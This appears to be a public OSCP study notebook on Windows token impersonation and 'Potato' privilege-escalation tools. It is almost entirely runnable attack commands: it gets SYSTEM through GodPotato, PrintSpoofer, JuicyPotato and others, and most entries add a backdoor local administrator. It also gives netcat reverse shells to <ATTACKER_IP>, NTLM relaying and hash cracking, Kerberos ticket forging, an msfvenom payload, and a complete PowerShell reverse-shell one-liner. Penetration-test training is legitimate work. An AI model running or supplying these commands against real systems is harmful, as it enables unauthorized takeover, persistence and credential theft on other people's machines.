# Windows Access Tokens & Potato Attacks

OSCP quick reference for Windows token impersonation and Potato privilege escalation.

> **Public notebook:** These pages are published openly. Do not add lab flags, passwords, API keys, client data, internal hostnames, or details from an active assessment. Use placeholders such as `<TARGET_IP>`, `<USERNAME>`, and `<REDACTED>`.

> **Scope:** For authorized security testing, lab work, and defensive research only. Tool compatibility depends on OS build, patch level, available privileges, and the coercion path exposed by the target.

## Access Tokens

Windows tokens maintain an authenticated session. Delegate tokens are used for interactive logons (console/RDP); impersonate tokens are used for non-interactive tasks such as network drives and logon scripts.

### Meterpreter `incognito`

```text
load incognito
list_tokens -u
impersonate_token ATTACKDEFENSE\\Administrator
getuid
```

`load incognito` loads the token extension, `list_tokens -u` enumerates available user tokens, `impersonate_token` switches to the target user's token, and `getuid` confirms the identity change.

## Core Concept

Most Potato attacks require `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`, typically held by IIS AppPool, SQL Server, and Windows service accounts. LocalPotato is the exception.

```text
Service account shell
  → coerce a SYSTEM service into authenticating to the attacker
    (DCOM, RPC, named pipe, EFS, Spooler, AppX, ADCS, RasMan)
  → capture token / NTLM authentication
  → impersonate SYSTEM → run command
```

## OSCP Decision Flow

```text
whoami /priv
├─ No SeImpersonatePrivilege
│  ├─ CertPotato (if ADCS + Machine template available)
│  ├─ KB5022282 missing? → LocalPotato (CVE-2023-21746)
│  └─ Otherwise use another privesc path
└─ SeImpersonatePrivilege
   ├─ Win7–Win10 ≤1803 / Server 2016 → JuicyPotato, PrintSpoofer, EfsPotato
   ├─ Win10 ≥1809 / Server 2019 → GodPotato → PrintSpoofer → EfsPotato/PetitPotato → RoguePotato
   ├─ Server 2022 / Win11 → GodPotato → PrintSpoofer → SigmaPotato → PrintNotifyPotato → RasManPotato
   ├─ Domain + ADCS HTTP → ADCSCoercePotato
   ├─ Already SYSTEM + active user session → RemotePotato0
   ├─ Desktop Win10/11 → AppxPotato
   └─ Unknown/hardened → MultiPotato or SweetPotato
```

Fallbacks: Spooler stopped → PrintNotifyPotato, EfsPotato/PetitPotato, RasManPotato. Local RPC/NTLM blocked → SigmaPotato/MultiPotato. Target can reach attacker → RoguePotato.

## Pre-Flight Checklist

```cmd
whoami
whoami /priv
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe list | findstr 5022282
sc query spooler
sc query AppXSvc
sc query RasMan
sc query Schedule
query session
icacls C:\Windows\Temp\
```

- Confirm `SeImpersonate` first.
- Missing `KB5022282` means LocalPotato may work without `SeImpersonate`.
- Check which coercion services are running before selecting a tool.
- Upload binaries to a writable directory such as `C:\Windows\Temp\`.

## Tool Playbook

### First Choices (Modern Windows)

#### GodPotato
**How:** NTLM reflection through DCOM/RPC (`IRemUnknown2`/OXID); no CLSID and no network required.

**Use on:** Win10 1809+, Server 2019/2022, Win11.

```cmd
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net user hacker Pass@123 /add && net localgroup administrators hacker /add"
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\shell.exe"
```

**Why:** `-cmd` wraps the command executed as SYSTEM. Test with `whoami` first, then add a local admin or launch a reverse shell.

#### PrintSpoofer
**How:** fake named pipe + Print Spooler `ImpersonatePrinterClient`; captures the Spooler's SYSTEM token.

**Use on:** Win10, Server 2016/2019 with Spooler running.

```cmd
sc query spooler
PrintSpoofer.exe -c "whoami"
PrintSpoofer.exe -i -c cmd.exe
PrintSpoofer.exe -c "cmd /c net user hacker Pass@123 /add && net localgroup administrators hacker /add"
PrintSpoofer.exe -c "C:\Windows\Temp\shell.exe"
```

**Why:** `-c` runs a command as SYSTEM; `-i` gives an interactive console. `CreateNamedPipe failed` usually means the Spooler is stopped—switch to PrintNotifyPotato or GodPotato.

#### SweetPotato
**How:** wrapper that auto-tries Spooler, DCOM, and EFS coercion paths.

**Use on:** unsure which path works; mixed/older builds.

```cmd
SweetPotato.exe -a "whoami"
SweetPotato.exe -e EfsPotato -a "cmd /c whoami"
SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
```

**Why:** `-a` runs a command in auto mode, `-e` forces the engine (`EfsPotato`, `PrintSpoofer`, `DCOM`, `WinRM`, `EfsRpc`), and `-p` runs a payload with `-a` arguments.

#### EfsPotato / PetitPotato
**How:** MS-EFSR RPC coercion via lsass/EFS into a named pipe; works with the Spooler stopped.

**Use on:** Win10+, Server 2016+ when EFS RPC is not blocked by GPO.

```cmd
EfsPotato.exe whoami
EfsPotato.exe "cmd /c net user hacker Pass@123 /add"
PetitPotato.exe -p "cmd /c whoami"
PetitPotato.exe -p "cmd /c C:\Windows\Temp\shell.exe"
```

**Why:** EfsPotato takes the command positionally; PetitPotato uses `-p`. Test `whoami` first; if EFS is blocked, use RasManPotato or GodPotato.

#### PrintNotifyPotato
**How:** Print Notify RPC coercion (separate from `spoolsv.exe`).

**Use on:** Spooler disabled but Print Notify still available.

```cmd
sc query spooler   :: confirm STOPPED
PrintNotifyPotato.exe -c "whoami"
PrintNotifyPotato.exe -c "cmd /c net user hacker Pass@123 /add"
```

**Why:** `-c` runs the SYSTEM command after the Print Notify service connects to the fake pipe. Fallback when PrintSpoofer cannot work.

#### RasManPotato
**How:** RasMan RPC coercion into a named pipe.

**Use on:** Win10+, Server 2012/2016/2019; fallback when Spooler and EFS are blocked.

```cmd
sc query RasMan
RasManPotato.exe -c "whoami"
RasManPotato.exe -c "cmd /c net user hacker Pass@123 /add"
```

**Why:** `-c` is the command run as SYSTEM. Check/start RasMan first (`sc start RasMan` if needed).

#### AppxPotato
**How:** coerces the AppX Deployment Service (`AppXSvc`) into connecting to a fake pipe.

**Use on:** desktop Win10/Win11 where `AppXSvc` is running; rarely useful on Server.

```cmd
sc query AppXSvc
AppxPotato.exe "whoami"
AppxPotato.exe "cmd /c net user hacker Pass@123 /add"
```

**Why:** command is positional. If AppXSvc is disabled or absent, choose another tool.

#### SigmaPotato
**How:** alternate RPC/COM coercion path aimed at patched Server 2022/Win11.

**Use on:** modern target where GodPotato and PrintSpoofer fail.

```cmd
SigmaPotato.exe "cmd /c whoami"
SigmaPotato.exe "cmd /c net user hacker Pass@123 /add"
```

**Why:** positional command; verify SYSTEM with `whoami` before making changes.

#### MultiPotato
**How:** framework that tries multiple coercion triggers (EFSR, PetitPotam, Spooler, RasMan, SplitImpersonation).

**Use on:** hardened/unknown environment when individual tools fail.

```cmd
MultiPotato.exe -t * -p C:\Windows\Temp\shell.exe -v
MultiPotato.exe -t EfsPotato -p C:\Windows\Temp\shell.exe
MultiPotato.exe -t * -c "cmd /c net user hacker Pass@123 /add"
```

**Why:** `-t *` tries every trigger, `-t <name>` selects one, `-p` is the payload, `-c` is an inline command, and `-v` shows which trigger succeeded.

#### ADCSCoercePotato
**How:** triggers HTTP NTLM authentication from SYSTEM through an ADCS HTTP enrollment endpoint and relays it locally.

**Use on:** domain-joined host with ADCS HTTP enrollment reachable (`/certsrv/`).

```cmd
whoami /fqdn
certutil -config - -ping
curl -v http://<CA_SERVER>/certsrv/
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c whoami"
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c net user hacker Pass@123 /add"
```

**Why:** `-t` selects the CA and `-c` is the command run as SYSTEM. A `401` NTLM prompt from `/certsrv/` confirms the HTTP enrollment surface; ESC8 uses the same weakness.

#### GenericPotato
**How:** SDK/custom listener; requires a separate SSRF/coercion trigger to make SYSTEM connect.

**Use on:** custom exploit chains.

```cmd
GenericPotato.exe -e HTTP -l 8000
GenericPotato.exe -e NamedPipe -l 9999
```

**Why:** starts the HTTP or named-pipe listener. Implement `IImpersonationTrigger.Trigger()` to call an RPC with `\\127.0.0.1\pipe\<pipeName>` and run `potato.Run("cmd /c whoami")`.

### DCOM / Legacy / Other

#### RottenPotato
**How:** DCOM activation + local NTLM relay + Incognito.

**Use on:** Win7/Server 2008 only; deprecated.

```cmd
RottenPotato.exe -t * -p C:\Windows\System32\cmd.exe
```

**Why:** `-t *` tries both token-creation APIs; `-p` specifies the program. Modern builds are patched.

#### JuicyPotato
**How:** DCOM CLSID activation → fake local COM listener → SYSTEM token.

**Use on:** Win7–Win10 ≤1803, Server 2008/2012/2016.

```cmd
JuicyPotato.exe -t * -p cmd.exe -a "/c whoami" -l 9999 -c {CLSID}
JuicyPotato.exe -t * -p C:\Windows\Temp\shell.exe -l 9999 -c {CLSID}
JuicyPotato.exe -l 1337 -p C:\shell.exe -c {e60687f7-01a1-40aa-86ac-db1cbf673334} -t *
```

**Why:** `-c` chooses an OS-specific SYSTEM COM object, `-l` sets the listener port, `-p`/`-a` set the program and arguments, and `-t *` tries both token APIs. Find CLSIDs with `GetCLSID.ps1` or the JuicyPotato repo.

#### JuicyPotatoNG
**How:** modern JuicyPotato using Kerberos DCOM / `LogonUser` type 9.

**Use on:** builds where the original JuicyPotato CLSIDs are patched.

```cmd
JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t *
JuicyPotatoNG.exe -p C:\Windows\System32\powershell.exe -t * -l 1337
```

**Why:** `-p` program, `-t *` tries both token APIs, `-l` listener port. Try after GodPotato on modern Windows.

#### RoguePotato
**How:** OXID resolver coercion; target connects to attacker TCP 135, which forwards to RoguePotato's target-side listener.

**Use on:** Win10 1809+/Server 2016+ when local COM paths fail and the target can reach the attacker.

```bash
# attacker
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
nc -lvnp 4444
```

```cmd
RoguePotato.exe -r <ATTACKER_IP> -e "C:\Windows\Temp\shell.exe" -l 9999
RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c net user hacker Pass@123 /add" -l 9999
```

**Why:** `-r` points the target at the fake OXID resolver, `-e` is the SYSTEM command, and `-l 9999` is the local target listener. TCP 135 must be reachable.

#### CandyPotato
**How:** DCOM + named-pipe hybrid.

**Use on:** Win10/Server 2019+ where pure DCOM relay is partially hardened.

```cmd
CandyPotato.exe -a "cmd /c whoami"
CandyPotato.exe -c "{CLSID}" -a whoami
CandyPotato.exe -p C:\Windows\Temp\shell.exe
```

**Why:** `-a` auto-selects/coerces and carries the command, `-c` supplies an optional CLSID, and `-p` launches a payload.

#### BravePotato
**How:** coerces SYSTEM through the `IRemUnknown2` DCOM interface.

**Use on:** niche fallback when GodPotato's path fails but DCOM is available.

```cmd
BravePotato.exe -c "cmd /c whoami"
BravePotato.exe -c "cmd /c net user hacker Pass@123 /add"
```

**Why:** `-c` is the command run as SYSTEM. Treat it as complementary to GodPotato.

#### DeadPotato
**How:** Task Scheduler / deprecated COM endpoint coercion.

**Use on:** situational; check Task Scheduler is running.

```cmd
sc query Schedule
DeadPotato.exe "whoami"
DeadPotato.exe "cmd /c net user hacker Pass@123 /add"
```

**Why:** command is positional. Verify SYSTEM before adding an account.

#### CoercedPotato
**How:** multiple RPC coercions (MS-EFSR, MS-RPRN); Spooler not required.

**Use on:** Spooler disabled or hardened modern hosts.

```cmd
CoercedPotato.exe -c whoami
CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

**Why:** `-c` supplies the command run after coercion. Test `whoami` before a payload.

### No SeImpersonate / Lateral / ADCS

#### LocalPotato (CVE-2023-21746)
**How:** Storage Broker COM NTLM reflection; does not require `SeImpersonatePrivilege`.

**Use on:** standard user on unpatched Win10/11/Server 2019/2022 (before Jan 2023).

```cmd
whoami /priv
wmic qfe list | findstr 5022282
LocalPotato.exe -i whoami
LocalPotato.exe -i "cmd /c net user hacker Pass@123 /add"
```

**Why:** missing `KB5022282` means vulnerable. `-i` selects interactive/token mode and the next argument is the command. Patched systems need another privesc path.

#### RemotePotato0
**How:** DCOM activation in another logged-in user's session captures their NTLMv2 hash.

**Use on:** already SYSTEM/Admin and another user (often a domain admin) has an active RDP session.

```cmd
query session
query user
RemotePotato0.exe -m 0 -r <ATTACKER_IP> -x <ATTACKER_IP> -p 9998 -s 1
```

```bash
# attacker
responder -I eth0 -v
# or
ntlmrelayx.py -t ldap://<DC_IP> --no-http-server -smb2support
hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt
```

**Why:** `-s` selects the target session, `-m 0` captures NTLMv2, `-r`/`-x` point to the attacker, and `-p` is the fake server port. This is post-SYSTEM lateral movement, not local privesc.

#### CertPotato (ADCS)
**How:** machine Kerberos ticket → ADCS Machine certificate → certificate auth → silver ticket. Not a local token-impersonation Potato.

**Use on:** `SeImpersonate` unavailable, domain-joined host, ADCS and Machine template available.

```powershell
.\Rubeus.exe tgtdeleg /nowrap
```

```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain corp.local -domain-sid <SID> -spn "cifs/machine" -nthash <MACHINE_HASH> administrator
```

**Why:** `tgtdeleg` gets a ticket and converts it to ccache; `certipy req -k` requests the Machine certificate; `certipy auth` authenticates with the PFX; `impacket-ticketer` forges a service ticket using the machine hash.

#### Historical
- **Hot Potato (2016):** NBNS/WPAD spoof + HTTP→SMB relay; patched by MS16-075.
- **LonelyPotato (2017):** RottenPotato logic without Meterpreter (`CreateProcessAsUser`); legacy/patched.

## Verify and Clean Up

```cmd
whoami
whoami /priv
whoami /groups
```

Confirm SYSTEM and the resulting privileges, then clean up added users, uploaded binaries, listeners, and modified files.

## Payload Quick Reference

```bash
# x64 reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe
```

```powershell
# PowerShell reverse shell one-liner
$c=New-Object Net.Sockets.TCPClient('<IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length)}
```

```bash
# Encode for -enc / -cmd flags (UTF-16LE)
echo -n '<PS_ONE_LINER>' | iconv -t UTF-16LE | base64 -w 0
```

## References

- Yggdrasil — *Potato Privilege Escalation Techniques* (17 Sep 2026)
- [sn0x notes — Potato Attacks](https://sn0xs-organization.gitbook.io/notes/red-team-notes/windows-privilege-escalation/potato-attacks)

### Tool Repositories

| Tool | Repository |
|---|---|
| RottenPotato | https://github.com/foxglovesec/RottenPotato |
| JuicyPotato / CLSIDs | https://github.com/ohpe/juicy-potato |
| RoguePotato | https://github.com/antonioCoco/RoguePotato |
| RemotePotato0 | https://github.com/antonioCoco/RemotePotato0 |
| PrintSpoofer | https://github.com/itm4n/PrintSpoofer |
| SweetPotato | https://github.com/CCob/SweetPotato |
| GodPotato | https://github.com/BeichenDream/GodPotato |
| EfsPotato | https://github.com/zcgonvh/EfsPotato |
| LocalPotato | https://github.com/decoder-it/LocalPotato |
| MultiPotato | https://github.com/S3cur3Th1sSh1t/MultiPotato |
| GenericPotato | https://github.com/micahvandeusen/GenericPotato |
| ADCSCoercePotato | https://github.com/decoder-it/adcscoercepotato |
| PetitPotam (original) | https://github.com/topotam/PetitPotam |
